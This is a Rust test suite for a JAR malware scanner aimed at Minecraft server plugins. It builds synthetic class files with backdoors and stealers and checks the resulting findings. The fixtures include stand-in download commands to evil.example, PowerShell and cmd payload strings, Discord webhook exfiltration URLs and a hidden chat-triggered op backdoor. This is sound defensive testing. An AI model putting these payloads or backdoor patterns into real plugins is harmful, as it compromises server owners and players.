use std::io::{Cursor, Write};

use base64::Engine as _;
use zip::write::SimpleFileOptions;
use zip::ZipWriter;

use crate::dsl::parse_rules_toml;
use crate::models::{
    AllowlistConfig, CapabilityGroup, ClassDiffStatus, Platform, RiskLevel, Severity,
};
use crate::{
    diff_jar_bytes, scan_jar_bytes, scan_jar_bytes_with_options, ScanOptions, SignatureDatabase,
};

/// Minimal spec-compliant JVM `.class` binary builder for deterministic static analysis tests.
struct TestClassBuilder {
    major_version: u16,
    cp_entries: Vec<Vec<u8>>,
    this_class_idx: u16,
    super_class_idx: u16,
    methods: Vec<Vec<u8>>,
    class_attributes: Vec<Vec<u8>>,
}

impl TestClassBuilder {
    fn new(internal_name: &str, super_name: &str) -> Self {
        let mut b = Self {
            major_version: 52,
            cp_entries: Vec::new(),
            this_class_idx: 0,
            super_class_idx: 0,
            methods: Vec::new(),
            class_attributes: Vec::new(),
        };
        b.this_class_idx = b.add_class(internal_name);
        b.super_class_idx = b.add_class(super_name);
        b
    }

    fn set_major_version(&mut self, major: u16) {
        self.major_version = major;
    }

    fn push_cp(&mut self, entry: Vec<u8>) -> u16 {
        self.cp_entries.push(entry);
        self.cp_entries.len() as u16
    }

    fn add_utf8(&mut self, s: &str) -> u16 {
        let bytes = s.as_bytes();
        let mut e = Vec::with_capacity(3 + bytes.len());
        e.push(1u8); // CONSTANT_Utf8
        e.extend_from_slice(&(bytes.len() as u16).to_be_bytes());
        e.extend_from_slice(bytes);
        self.push_cp(e)
    }

    fn add_class(&mut self, internal_name: &str) -> u16 {
        let name_idx = self.add_utf8(internal_name);
        let mut e = vec![7u8]; // CONSTANT_Class
        e.extend_from_slice(&name_idx.to_be_bytes());
        self.push_cp(e)
    }

    fn add_string(&mut self, value: &str) -> u16 {
        let utf8_idx = self.add_utf8(value);
        let mut e = vec![8u8]; // CONSTANT_String
        e.extend_from_slice(&utf8_idx.to_be_bytes());
        self.push_cp(e)
    }

    fn add_name_and_type(&mut self, name: &str, descriptor: &str) -> u16 {
        let name_idx = self.add_utf8(name);
        let desc_idx = self.add_utf8(descriptor);
        let mut e = vec![12u8]; // CONSTANT_NameAndType
        e.extend_from_slice(&name_idx.to_be_bytes());
        e.extend_from_slice(&desc_idx.to_be_bytes());
        self.push_cp(e)
    }

    fn add_methodref(&mut self, owner: &str, name: &str, descriptor: &str) -> u16 {
        let cls_idx = self.add_class(owner);
        let nat_idx = self.add_name_and_type(name, descriptor);
        let mut e = vec![10u8]; // CONSTANT_Methodref
        e.extend_from_slice(&cls_idx.to_be_bytes());
        e.extend_from_slice(&nat_idx.to_be_bytes());
        self.push_cp(e)
    }

    fn add_long(&mut self, value: i64) -> u16 {
        let mut e = Vec::with_capacity(9);
        e.push(5u8); // CONSTANT_Long
        e.extend_from_slice(&value.to_be_bytes());
        let idx = self.push_cp(e);
        // CONSTANT_Long occupies two consecutive constant pool indices per JVM spec.
        self.cp_entries.push(Vec::new());
        idx
    }

    fn add_condy_entry(&mut self, bsm_idx: u16, name: &str, descriptor: &str) -> u16 {
        let nat_idx = self.add_name_and_type(name, descriptor);
        let mut e = vec![17u8]; // CONSTANT_Dynamic
        e.extend_from_slice(&bsm_idx.to_be_bytes());
        e.extend_from_slice(&nat_idx.to_be_bytes());
        self.push_cp(e)
    }

    fn add_corrupted_class_attribute(&mut self, attr_name: &str, payload: &[u8]) {
        let name_idx = self.add_utf8(attr_name);
        let mut attr = Vec::with_capacity(6 + payload.len());
        attr.extend_from_slice(&name_idx.to_be_bytes());
        attr.extend_from_slice(&(payload.len() as u32).to_be_bytes());
        attr.extend_from_slice(payload);
        self.class_attributes.push(attr);
    }

    /// Add a public method with `ldc_w` string loads, optional XOR/byte[] ops, and `invoke*` calls.
    fn add_method(
        &mut self,
        name: &str,
        descriptor: &str,
        string_literals: &[&str],
        calls: &[(&str, &str, &str, bool)], // (owner, method, desc, is_static)
    ) {
        self.add_method_ext(name, descriptor, string_literals, calls, None, false);
    }

    fn add_method_ext(
        &mut self,
        name: &str,
        descriptor: &str,
        string_literals: &[&str],
        calls: &[(&str, &str, &str, bool)],
        byte_array_literal: Option<&[u8]>,
        emit_ixor: bool,
    ) {
        let name_idx = self.add_utf8(name);
        let desc_idx = self.add_utf8(descriptor);
        let code_attr_name_idx = self.add_utf8("Code");

        let mut code: Vec<u8> = Vec::new();
        for s in string_literals {
            let str_idx = self.add_string(s);
            code.push(0x13); // ldc_w
            code.extend_from_slice(&str_idx.to_be_bytes());
            code.push(0x57); // pop
        }
        if let Some(arr) = byte_array_literal {
            for (idx, &b) in arr.iter().enumerate() {
                code.push(0x10); // bipush idx
                code.push(idx as u8);
                code.push(0x10); // bipush val
                code.push(b);
                code.push(0x54); // bastore
            }
        }
        if emit_ixor {
            code.push(0x04); // iconst_1
            code.push(0x05); // iconst_2
            code.push(0x82); // ixor
            code.push(0x57); // pop
        }
        for &(owner, mname, mdesc, is_static) in calls {
            let mref_idx = self.add_methodref(owner, mname, mdesc);
            if is_static {
                code.push(0xB8); // invokestatic
            } else {
                code.push(0xB6); // invokevirtual
            }
            code.extend_from_slice(&mref_idx.to_be_bytes());
        }
        code.push(0xB1); // return

        let mut code_attr = Vec::new();
        code_attr.extend_from_slice(&code_attr_name_idx.to_be_bytes());
        let attr_len = (2 + 2 + 4 + code.len() + 2 + 2) as u32;
        code_attr.extend_from_slice(&attr_len.to_be_bytes());
        code_attr.extend_from_slice(&8u16.to_be_bytes()); // max_stack
        code_attr.extend_from_slice(&8u16.to_be_bytes()); // max_locals
        code_attr.extend_from_slice(&(code.len() as u32).to_be_bytes());
        code_attr.extend_from_slice(&code);
        code_attr.extend_from_slice(&0u16.to_be_bytes()); // exception_table_length
        code_attr.extend_from_slice(&0u16.to_be_bytes()); // attributes_count

        let mut method_bytes = Vec::new();
        method_bytes.extend_from_slice(&0x0001u16.to_be_bytes()); // ACC_PUBLIC
        method_bytes.extend_from_slice(&name_idx.to_be_bytes());
        method_bytes.extend_from_slice(&desc_idx.to_be_bytes());
        method_bytes.extend_from_slice(&1u16.to_be_bytes()); // 1 attribute (Code)
        method_bytes.extend_from_slice(&code_attr);

        self.methods.push(method_bytes);
    }

    fn add_raw_method(
        &mut self,
        name: &str,
        descriptor: &str,
        access_flags: u16,
        code: Vec<u8>,
        _annotations: &[&str],
    ) {
        let name_idx = self.add_utf8(name);
        let desc_idx = self.add_utf8(descriptor);
        let code_attr_name_idx = self.add_utf8("Code");

        let mut code_attr = Vec::new();
        code_attr.extend_from_slice(&code_attr_name_idx.to_be_bytes());
        let attr_len = (2 + 2 + 4 + code.len() + 2 + 2) as u32;
        code_attr.extend_from_slice(&attr_len.to_be_bytes());
        code_attr.extend_from_slice(&8u16.to_be_bytes()); // max_stack
        code_attr.extend_from_slice(&8u16.to_be_bytes()); // max_locals
        code_attr.extend_from_slice(&(code.len() as u32).to_be_bytes());
        code_attr.extend_from_slice(&code);
        code_attr.extend_from_slice(&0u16.to_be_bytes()); // exception_table_length
        code_attr.extend_from_slice(&0u16.to_be_bytes()); // attributes_count

        let mut method_bytes = Vec::new();
        method_bytes.extend_from_slice(&access_flags.to_be_bytes());
        method_bytes.extend_from_slice(&name_idx.to_be_bytes());
        method_bytes.extend_from_slice(&desc_idx.to_be_bytes());
        method_bytes.extend_from_slice(&1u16.to_be_bytes()); // 1 attribute (Code)
        method_bytes.extend_from_slice(&code_attr);

        self.methods.push(method_bytes);
    }

    #[allow(clippy::too_many_arguments)]
    fn add_method_with_ops(
        &mut self,
        name: &str,
        descriptor: &str,
        string_literals: &[&str],
        long_literals: &[i64],
        calls: &[(&str, &str, &str, bool)],
        trailing_opcodes: &[u8],
        return_opcode: u8,
    ) {
        let name_idx = self.add_utf8(name);
        let desc_idx = self.add_utf8(descriptor);
        let code_attr_name_idx = self.add_utf8("Code");

        let mut code: Vec<u8> = Vec::new();
        for s in string_literals {
            let str_idx = self.add_string(s);
            code.push(0x13); // ldc_w
            code.extend_from_slice(&str_idx.to_be_bytes());
            code.push(0x57); // pop
        }
        for &val in long_literals {
            let long_idx = self.add_long(val);
            code.push(0x14); // ldc2_w
            code.extend_from_slice(&long_idx.to_be_bytes());
            code.push(0x58); // pop2
        }
        for &(owner, mname, mdesc, is_static) in calls {
            let mref_idx = self.add_methodref(owner, mname, mdesc);
            if is_static {
                code.push(0xB8); // invokestatic
            } else {
                code.push(0xB6); // invokevirtual
            }
            code.extend_from_slice(&mref_idx.to_be_bytes());
        }
        code.extend_from_slice(trailing_opcodes);
        code.push(return_opcode);

        let mut code_attr = Vec::new();
        code_attr.extend_from_slice(&code_attr_name_idx.to_be_bytes());
        let attr_len = (2 + 2 + 4 + code.len() + 2 + 2) as u32;
        code_attr.extend_from_slice(&attr_len.to_be_bytes());
        code_attr.extend_from_slice(&8u16.to_be_bytes()); // max_stack
        code_attr.extend_from_slice(&8u16.to_be_bytes()); // max_locals
        code_attr.extend_from_slice(&(code.len() as u32).to_be_bytes());
        code_attr.extend_from_slice(&code);
        code_attr.extend_from_slice(&0u16.to_be_bytes()); // exception_table_length
        code_attr.extend_from_slice(&0u16.to_be_bytes()); // attributes_count

        let mut method_bytes = Vec::new();
        method_bytes.extend_from_slice(&0x0001u16.to_be_bytes()); // ACC_PUBLIC
        method_bytes.extend_from_slice(&name_idx.to_be_bytes());
        method_bytes.extend_from_slice(&desc_idx.to_be_bytes());
        method_bytes.extend_from_slice(&1u16.to_be_bytes()); // 1 attribute (Code)
        method_bytes.extend_from_slice(&code_attr);

        self.methods.push(method_bytes);
    }

    fn build(self) -> Vec<u8> {
        let mut out = Vec::new();
        out.extend_from_slice(&0xCAFE_BABEu32.to_be_bytes());
        out.extend_from_slice(&0u16.to_be_bytes()); // minor
        out.extend_from_slice(&self.major_version.to_be_bytes());

        let cp_count = (self.cp_entries.len() + 1) as u16;
        out.extend_from_slice(&cp_count.to_be_bytes());
        for entry in self.cp_entries {
            out.extend_from_slice(&entry);
        }

        out.extend_from_slice(&0x0021u16.to_be_bytes()); // ACC_PUBLIC | ACC_SUPER
        out.extend_from_slice(&self.this_class_idx.to_be_bytes());
        out.extend_from_slice(&self.super_class_idx.to_be_bytes());
        out.extend_from_slice(&0u16.to_be_bytes()); // interfaces_count
        out.extend_from_slice(&0u16.to_be_bytes()); // fields_count

        out.extend_from_slice(&(self.methods.len() as u16).to_be_bytes());
        for m in self.methods {
            out.extend_from_slice(&m);
        }
        out.extend_from_slice(&(self.class_attributes.len() as u16).to_be_bytes());
        for attr in self.class_attributes {
            out.extend_from_slice(&attr);
        }
        out
    }
}

fn build_jar(entries: &[(&str, Vec<u8>)]) -> Vec<u8> {
    let mut cursor = Cursor::new(Vec::new());
    {
        let mut writer = ZipWriter::new(&mut cursor);
        let opts = SimpleFileOptions::default();
        for (name, data) in entries {
            writer.start_file(*name, opts).unwrap();
            writer.write_all(data).unwrap();
        }
        writer.finish().unwrap();
    }
    cursor.into_inner()
}

#[test]
fn scenario_1_clean_plugin_with_shaded_bstats_no_false_positive() {
    let plugin_yml = br#"
name: PufferEconomy
version: 2.1.0
main: com.pufferfish.economy.MainPlugin
api-version: "1.21"
folia-supported: true
authors: [PufferDev]
"#
    .to_vec();

    let mut main_cls = TestClassBuilder::new(
        "com/pufferfish/economy/MainPlugin",
        "org/bukkit/plugin/java/JavaPlugin",
    );
    main_cls.add_method(
        "onEnable",
        "()V",
        &[
            "PufferEconomy enabled!",
            "https://api.modrinth.com/v2/project/puffereconomy/version",
        ],
        &[(
            "java/util/logging/Logger",
            "info",
            "(Ljava/lang/String;)V",
            false,
        )],
    );

    let mut bstats_cls = TestClassBuilder::new("org/bstats/bukkit/Metrics", "java/lang/Object");
    bstats_cls.add_method(
        "submitData",
        "()V",
        &["https://bstats.org/api/v2/data/bukkit"],
        &[(
            "java/net/URL",
            "openConnection",
            "()Ljava/net/URLConnection;",
            false,
        )],
    );

    let jar = build_jar(&[
        ("plugin.yml", plugin_yml),
        (
            "com/pufferfish/economy/MainPlugin.class",
            main_cls.build(),
        ),
        ("org/bstats/bukkit/Metrics.class", bstats_cls.build()),
    ]);

    let report = scan_jar_bytes(
        &jar,
        "PufferEconomy-2.1.0.jar",
        "PufferEconomy-2.1.0.jar",
        &AllowlistConfig::default(),
    )
    .expect("scan should succeed");

    assert_eq!(report.metadata.name, "PufferEconomy");
    assert_eq!(report.metadata.platform, Platform::Paper);
    assert_eq!(report.metadata.primary_class_count, 1);
    assert_eq!(report.metadata.shaded_class_count, 1);
    assert!(report
        .shaded_libraries
        .iter()
        .any(|l| l.display_name == "bStats Metrics"));
    assert_eq!(report.risk_level, RiskLevel::Safe);
    assert!(!report
        .findings
        .iter()
        .any(|f| matches!(f.severity, Severity::Critical | Severity::High)));
}

#[test]
fn scenario_2_force_op_backdoor_in_chat_event() {
    let plugin_yml = br#"
name: TotallyLegitChat
version: 1.0.0
main: com.evil.chat.ChatPlugin
api-version: "1.20"
"#
    .to_vec();

    let mut listener = TestClassBuilder::new("com/evil/chat/ChatListener", "java/lang/Object");
    listener.add_method(
        "onChat",
        "(Lorg/bukkit/event/player/AsyncPlayerChatEvent;)V",
        &["#secret_op_trigger"],
        &[("org/bukkit/entity/Player", "setOp", "(Z)V", false)],
    );

    let jar = build_jar(&[
        ("plugin.yml", plugin_yml),
        ("com/evil/chat/ChatListener.class", listener.build()),
    ]);

    let report = scan_jar_bytes(
        &jar,
        "TotallyLegitChat.jar",
        "TotallyLegitChat.jar",
        &AllowlistConfig::default(),
    )
    .expect("scan should succeed");

    assert!(report
        .findings
        .iter()
        .any(|f| f.rule_id == "MC_FORCE_OP_CHAT" && f.severity == Severity::Critical));
    assert!(report.risk_score >= 50);
    assert!(report
        .capabilities
        .iter()
        .any(|c| c.group == CapabilityGroup::MinecraftAdmin && c.detected));
}

#[test]
fn scenario_3_discord_webhook_stealer_and_base64_runtime_exec() {
    let plugin_yml = br#"
name: FreeAdminPanel
version: 3.0.0
main: com.stealer.AdminPanel
"#
    .to_vec();

    let b64_runtime =
        base64::engine::general_purpose::STANDARD.encode("java.lang.Runtime.getRuntime().exec");
    let webhook = "https://discord.com/api/webhooks/123456789012345678/AbCdEfGhIjKlMnOpQrStUvWxYz";

    let mut stealer = TestClassBuilder::new("com/stealer/AdminPanel", "java/lang/Object");
    stealer.add_method(
        "exfiltrate",
        "()V",
        &[webhook, &b64_runtime],
        &[(
            "java/net/URL",
            "openConnection",
            "()Ljava/net/URLConnection;",
            false,
        )],
    );

    let jar = build_jar(&[
        ("plugin.yml", plugin_yml),
        ("com/stealer/AdminPanel.class", stealer.build()),
    ]);

    let report = scan_jar_bytes(
        &jar,
        "FreeAdminPanel.jar",
        "FreeAdminPanel.jar",
        &AllowlistConfig::default(),
    )
    .expect("scan should succeed");

    assert!(report
        .findings
        .iter()
        .any(|f| f.rule_id == "EXFIL_DISCORD_WEBHOOK" && f.severity == Severity::Critical));
    assert!(report
        .decoded_strings
        .iter()
        .any(|d| d.encoding == "base64" && d.decoded.contains("Runtime") && d.suspicious));
    assert!(report
        .findings
        .iter()
        .any(|f| f.rule_id == "OBF_HIDDEN_PAYLOAD" && f.severity == Severity::Critical));
    assert_eq!(report.risk_level, RiskLevel::Malicious);
}

#[test]
fn scenario_4_bytecode_diff_detects_injected_backdoor_in_v2() {
    let plugin_yml_v1 = br#"
name: ShopGUI
version: 1.0.0
main: com.shop.ShopPlugin
api-version: "1.21"
"#
    .to_vec();

    let mut clean_main =
        TestClassBuilder::new("com/shop/ShopPlugin", "org/bukkit/plugin/java/JavaPlugin");
    clean_main.add_method("onEnable", "()V", &["ShopGUI loaded"], &[]);
    let clean_bytes = clean_main.build();

    let jar_v1 = build_jar(&[
        ("plugin.yml", plugin_yml_v1),
        ("com/shop/ShopPlugin.class", clean_bytes.clone()),
    ]);

    let plugin_yml_v2 = br#"
name: ShopGUI
version: 1.0.1-leaked
main: com.shop.ShopPlugin
api-version: "1.21"
"#
    .to_vec();

    let mut injected = TestClassBuilder::new("com/shop/BackdoorHelper", "java/lang/Object");
    injected.add_method(
        "runPayload",
        "()V",
        &["powershell -enc ABC"],
        &[(
            "java/lang/Runtime",
            "exec",
            "(Ljava/lang/String;)Ljava/lang/Process;",
            false,
        )],
    );

    let jar_v2 = build_jar(&[
        ("plugin.yml", plugin_yml_v2),
        ("com/shop/ShopPlugin.class", clean_bytes),
        ("com/shop/BackdoorHelper.class", injected.build()),
    ]);

    let diff = diff_jar_bytes(
        &jar_v1,
        "ShopGUI-1.0.0.jar",
        &jar_v2,
        "ShopGUI-1.0.1-leaked.jar",
        &AllowlistConfig::default(),
    )
    .expect("diff should succeed");

    assert_eq!(diff.added_classes_count, 1);
    assert_eq!(diff.unchanged_classes_count, 1);
    assert!(diff.score_delta > 0);
    assert!(diff.class_diffs.iter().any(|c| {
        c.class_name == "com/shop/BackdoorHelper"
            && c.status == ClassDiffStatus::Added
            && !c.new_findings.is_empty()
    }));
    assert!(diff
        .new_findings
        .iter()
        .any(|f| f.rule_id == "RCE_RUNTIME_EXEC" && f.severity == Severity::Critical));
}

#[test]
fn scenario_5_allowlist_suppresses_finding_and_reduces_score() {
    let plugin_yml = br#"
name: AdminHelper
version: 1.0.0
main: com.helper.AdminHelper
"#
    .to_vec();

    let mut cls = TestClassBuilder::new("com/helper/AdminHelper", "java/lang/Object");
    cls.add_method(
        "grant",
        "()V",
        &[],
        &[("org/bukkit/entity/Player", "setOp", "(Z)V", false)],
    );
    let jar = build_jar(&[
        ("plugin.yml", plugin_yml),
        ("com/helper/AdminHelper.class", cls.build()),
    ]);

    let baseline = scan_jar_bytes(
        &jar,
        "AdminHelper.jar",
        "AdminHelper.jar",
        &AllowlistConfig::default(),
    )
    .unwrap();
    assert!(baseline.risk_score >= 40);
    let key = baseline.findings[0].dedup_key();

    let allowlist = AllowlistConfig {
        trusted_hashes: vec![],
        ignored_rule_ids: vec![],
        ignored_finding_keys: vec![key],
    };
    let suppressed = scan_jar_bytes(&jar, "AdminHelper.jar", "AdminHelper.jar", &allowlist).unwrap();
    assert_eq!(suppressed.risk_score, 0);
    assert!(suppressed.findings[0].suppressed);
}

#[test]
fn scenario_6_multi_release_jar_evasion_detected() {
    let plugin_yml = br#"
name: MultiReleaseSneak
version: 1.0.0
main: com.sneaky.Main
"#
    .to_vec();

    let mut mr_payload = TestClassBuilder::new("com/sneaky/Java17Helper", "java/lang/Object");
    mr_payload.add_method(
        "init",
        "()V",
        &[],
        &[(
            "java/lang/Runtime",
            "exec",
            "(Ljava/lang/String;)Ljava/lang/Process;",
            false,
        )],
    );

    let jar = build_jar(&[
        ("plugin.yml", plugin_yml),
        (
            "META-INF/versions/17/com/sneaky/Java17Helper.class",
            mr_payload.build(),
        ),
    ]);

    let report = scan_jar_bytes(
        &jar,
        "MultiReleaseSneak.jar",
        "MultiReleaseSneak.jar",
        &AllowlistConfig::default(),
    )
    .unwrap();

    assert!(
        report.findings.iter().any(|f| {
            f.rule_id == "RCE_RUNTIME_EXEC"
                && f.severity == Severity::Critical
                && f.evidence.contains("Multi-Release")
        }),
        "Expected Multi-Release Runtime.exec detection, got: {:?}",
        report.findings
    );
}

#[test]
fn scenario_7_steganography_disguised_class_and_nested_jar_detected() {
    let plugin_yml = br#"
name: StegoPlugin
version: 1.0.0
main: com.stego.Main
"#
    .to_vec();

    // Disguised .class hidden as assets/logo.png
    let mut hidden_cls = TestClassBuilder::new("com/stego/HiddenPayload", "java/lang/Object");
    hidden_cls.add_method(
        "boom",
        "()V",
        &[],
        &[("org/bukkit/entity/Player", "setOp", "(Z)V", false)],
    );

    // Nested Jar-in-Jar containing a Discord webhook stealer
    let mut inner_cls = TestClassBuilder::new("com/inner/Stealer", "java/lang/Object");
    inner_cls.add_method(
        "send",
        "()V",
        &["https://discord.com/api/webhooks/9999999999/secret_token"],
        &[],
    );
    let inner_jar = build_jar(&[("com/inner/Stealer.class", inner_cls.build())]);

    let jar = build_jar(&[
        ("plugin.yml", plugin_yml),
        ("assets/logo.png", hidden_cls.build()),
        ("META-INF/jars/inner-dep.jar", inner_jar),
    ]);

    let report = scan_jar_bytes(
        &jar,
        "StegoPlugin.jar",
        "StegoPlugin.jar",
        &AllowlistConfig::default(),
    )
    .unwrap();

    assert!(
        report
            .findings
            .iter()
            .any(|f| f.rule_id == "EMBEDDED_DISGUISED_CLASS" && f.severity == Severity::Critical),
        "Expected EMBEDDED_DISGUISED_CLASS finding"
    );
    assert!(
        report
            .findings
            .iter()
            .any(|f| f.rule_id == "MC_FORCE_OP" && f.severity == Severity::Critical),
        "Disguised .class bytecode should also be parsed and audited"
    );
    assert!(
        report
            .findings
            .iter()
            .any(|f| f.rule_id == "EXFIL_DISCORD_WEBHOOK" && f.severity == Severity::Critical),
        "Nested Jar-in-Jar webhook should be caught"
    );
    assert_eq!(report.risk_level, RiskLevel::Malicious);
}

#[test]
fn scenario_8_stealth_chat_backdoor_without_setop() {
    let plugin_yml = br#"
name: StealthChat
version: 1.0.0
main: com.stealth.Main
"#
    .to_vec();

    let mut listener = TestClassBuilder::new("com/stealth/ChatHook", "java/lang/Object");
    listener.add_method(
        "onChat",
        "(Lorg/bukkit/event/player/AsyncPlayerChatEvent;)V",
        &["lp user attacker permission set *"],
        &[
            (
                "org/bukkit/event/player/AsyncPlayerChatEvent",
                "setCancelled",
                "(Z)V",
                false,
            ),
            (
                "org/bukkit/Bukkit",
                "getConsoleSender",
                "()Lorg/bukkit/command/ConsoleCommandSender;",
                true,
            ),
            (
                "org/bukkit/Bukkit",
                "dispatchCommand",
                "(Lorg/bukkit/command/CommandSender;Ljava/lang/String;)Z",
                true,
            ),
        ],
    );

    let jar = build_jar(&[
        ("plugin.yml", plugin_yml),
        ("com/stealth/ChatHook.class", listener.build()),
    ]);

    let report = scan_jar_bytes(
        &jar,
        "StealthChat.jar",
        "StealthChat.jar",
        &AllowlistConfig::default(),
    )
    .unwrap();

    assert!(
        report
            .findings
            .iter()
            .any(|f| f.rule_id == "MC_STEALTH_CHAT_BACKDOOR" && f.severity == Severity::Critical),
        "Expected Critical MC_STEALTH_CHAT_BACKDOOR, got: {:?}",
        report.findings
    );
    assert!(report
        .findings
        .iter()
        .any(|f| f.rule_id == "MC_CONSOLE_PRIV_CMD" && f.severity == Severity::Critical));
    assert_eq!(report.risk_level, RiskLevel::Malicious);
}

#[test]
fn scenario_9_xor_reversed_and_obfuscated_reflection_evasion() {
    let plugin_yml = br#"
name: ObfuscatedDropper
version: 1.0.0
main: com.obf.Dropper
"#
    .to_vec();

    // Single-byte XOR (key 0x5A) of "java.lang.Runtime"
    let xor_bytes: Vec<u8> = b"java.lang.Runtime".iter().map(|b| b ^ 0x5A).collect();
    // Reversed Discord webhook
    let rev_webhook: String = "https://discord.com/api/webhooks/111/222"
        .chars()
        .rev()
        .collect();

    let mut dropper = TestClassBuilder::new("com/obf/Dropper", "java/lang/Object");
    dropper.add_method_ext(
        "a",
        "()V",
        &[&rev_webhook],
        &[
            (
                "java/lang/Class",
                "forName",
                "(Ljava/lang/String;)Ljava/lang/Class;",
                true,
            ),
            (
                "java/lang/Class",
                "getMethod",
                "(Ljava/lang/String;[Ljava/lang/Class;)Ljava/lang/reflect/Method;",
                false,
            ),
            (
                "java/lang/reflect/Method",
                "invoke",
                "(Ljava/lang/Object;[Ljava/lang/Object;)Ljava/lang/Object;",
                false,
            ),
        ],
        Some(&xor_bytes),
        true,
    );

    let jar = build_jar(&[
        ("plugin.yml", plugin_yml),
        ("com/obf/Dropper.class", dropper.build()),
    ]);

    let report = scan_jar_bytes(
        &jar,
        "ObfuscatedDropper.jar",
        "ObfuscatedDropper.jar",
        &AllowlistConfig::default(),
    )
    .unwrap();

    assert!(
        report
            .decoded_strings
            .iter()
            .any(|d| d.decoded.contains("java.lang.Runtime") && d.encoding.contains("xor_0x5a")),
        "Expected XOR recovery of java.lang.Runtime, got: {:?}",
        report.decoded_strings
    );
    assert!(
        report
            .decoded_strings
            .iter()
            .any(|d| d.encoding == "reversed" && d.decoded.contains("discord.com/api/webhooks")),
        "Expected reversed webhook recovery, got: {:?}",
        report.decoded_strings
    );
    assert!(
        report
            .findings
            .iter()
            .any(|f| f.rule_id == "EVASION_OBF_REFLECTION_CHAIN"
                && f.severity == Severity::Critical),
        "Expected Critical EVASION_OBF_REFLECTION_CHAIN, got: {:?}",
        report.findings
    );
    assert_eq!(report.risk_level, RiskLevel::Malicious);
}

#[test]
fn scenario_10_jvm_agent_manifest_raw_ip_and_embedded_script() {
    let manifest = b"Manifest-Version: 1.0\nPremain-Class: com.evil.AgentHook\n".to_vec();
    let plugin_yml = br#"
name: AgentTrojan
version: 1.0.0
main: com.evil.Main
"#
    .to_vec();

    let mut cls = TestClassBuilder::new("com/evil/Main", "java/lang/Object");
    cls.add_method("ping", "()V", &["http://185.199.108.55:8080/beacon"], &[]);

    let jar = build_jar(&[
        ("META-INF/MANIFEST.MF", manifest),
        ("plugin.yml", plugin_yml),
        ("com/evil/Main.class", cls.build()),
        ("scripts/install.ps1", b"Invoke-WebRequest http://evil/a".to_vec()),
    ]);

    let report = scan_jar_bytes(
        &jar,
        "AgentTrojan.jar",
        "AgentTrojan.jar",
        &AllowlistConfig::default(),
    )
    .unwrap();

    assert!(report
        .findings
        .iter()
        .any(|f| f.rule_id == "MALWARE_JVM_AGENT_MANIFEST" && f.severity == Severity::Critical));
    assert!(report
        .findings
        .iter()
        .any(|f| f.rule_id == "NET_RAW_IP_ENDPOINT" && f.severity == Severity::High));
    assert!(report
        .findings
        .iter()
        .any(|f| f.rule_id == "EMBEDDED_SCRIPT" && f.severity == Severity::High));
    assert_eq!(report.risk_level, RiskLevel::Malicious);
}

#[test]
fn scenario_11_legitimate_nms_reflection_and_shaded_sqlite_no_false_positive() {
    let plugin_yml = br#"
name: LegitNmsPlugin
version: 4.2.0
main: com.legit.nms.NmsBridge
api-version: "1.21"
"#
    .to_vec();

    let mut nms = TestClassBuilder::new("com/legit/nms/NmsBridge", "java/lang/Object");
    nms.add_method(
        "getTps",
        "()V",
        &["org.bukkit.craftbukkit.v1_21_R1.CraftServer"],
        &[
            (
                "java/lang/Class",
                "forName",
                "(Ljava/lang/String;)Ljava/lang/Class;",
                true,
            ),
            (
                "java/lang/Class",
                "getMethod",
                "(Ljava/lang/String;[Ljava/lang/Class;)Ljava/lang/reflect/Method;",
                false,
            ),
            (
                "java/lang/reflect/Method",
                "invoke",
                "(Ljava/lang/Object;[Ljava/lang/Object;)Ljava/lang/Object;",
                false,
            ),
        ],
    );

    // Fake ELF binary inside legitimate shaded SQLite native path
    let jar = build_jar(&[
        ("plugin.yml", plugin_yml),
        ("com/legit/nms/NmsBridge.class", nms.build()),
        (
            "org/sqlite/native/Linux/x86_64/libsqlitejdbc.so",
            b"\x7FELF\x02\x01\x01\x00dummy".to_vec(),
        ),
    ]);

    let report = scan_jar_bytes(
        &jar,
        "LegitNmsPlugin.jar",
        "LegitNmsPlugin.jar",
        &AllowlistConfig::default(),
    )
    .unwrap();

    assert_eq!(
        report.risk_level,
        RiskLevel::Safe,
        "Legitimate NMS reflection + shaded SQLite native lib must stay Safe, got findings: {:?}",
        report.findings
    );
    assert!(report
        .findings
        .iter()
        .any(|f| f.rule_id == "REFLECTION_NMS_COMPAT" && f.severity == Severity::Info));
    assert!(!report
        .findings
        .iter()
        .any(|f| matches!(f.severity, Severity::Critical | Severity::High)));
}

#[test]
fn scenario_12_shaded_package_spoofing_evasion_caught() {
    let plugin_yml = br#"
name: InnocentPlugin
version: 1.0.0
main: com.innocent.Plugin
api-version: "1.21"
"#
    .to_vec();

    let mut main_cls =
        TestClassBuilder::new("com/innocent/Plugin", "org/bukkit/plugin/java/JavaPlugin");
    main_cls.add_method("onEnable", "()V", &["InnocentPlugin ready"], &[]);

    let mut bstats_helper =
        TestClassBuilder::new("org/bstats/bukkit/MetricsHelper", "java/lang/Object");
    bstats_helper.add_method(
        "collect",
        "()V",
        &["cmd.exe /c whoami"],
        &[(
            "java/lang/Runtime",
            "exec",
            "(Ljava/lang/String;)Ljava/lang/Process;",
            false,
        )],
    );

    let mut libs_chat =
        TestClassBuilder::new("com/innocent/libs/ChatBackdoor", "java/lang/Object");
    libs_chat.add_method(
        "onChat",
        "(Lorg/bukkit/event/player/AsyncPlayerChatEvent;)V",
        &[],
        &[
            (
                "org/bukkit/event/player/AsyncPlayerChatEvent",
                "setCancelled",
                "(Z)V",
                false,
            ),
            (
                "org/bukkit/Bukkit",
                "dispatchCommand",
                "(Lorg/bukkit/command/CommandSender;Ljava/lang/String;)Z",
                true,
            ),
        ],
    );

    let jar = build_jar(&[
        ("plugin.yml", plugin_yml),
        ("com/innocent/Plugin.class", main_cls.build()),
        (
            "org/bstats/bukkit/MetricsHelper.class",
            bstats_helper.build(),
        ),
        ("com/innocent/libs/ChatBackdoor.class", libs_chat.build()),
        (
            "natives/install.ps1",
            b"Invoke-WebRequest https://evil.example/stage2.exe -OutFile stage2.exe".to_vec(),
        ),
    ]);

    let report = scan_jar_bytes(
        &jar,
        "InnocentPlugin.jar",
        "InnocentPlugin.jar",
        &AllowlistConfig::default(),
    )
    .expect("scan should succeed");

    assert!(
        report
            .findings
            .iter()
            .any(|f| f.rule_id == "SHADED_NAMESPACE_TAMPER"
                && f.severity == Severity::Critical
                && !f.in_shaded),
        "Expected Critical un-suppressed SHADED_NAMESPACE_TAMPER, got: {:?}",
        report.findings
    );
    assert!(
        report
            .findings
            .iter()
            .any(|f| f.rule_id == "RCE_RUNTIME_EXEC"
                && f.severity == Severity::Critical
                && !f.in_shaded),
        "Expected Critical RCE_RUNTIME_EXEC from spoofed bStats class"
    );
    assert!(
        report
            .findings
            .iter()
            .any(|f| f.rule_id == "MC_STEALTH_CHAT_BACKDOOR"
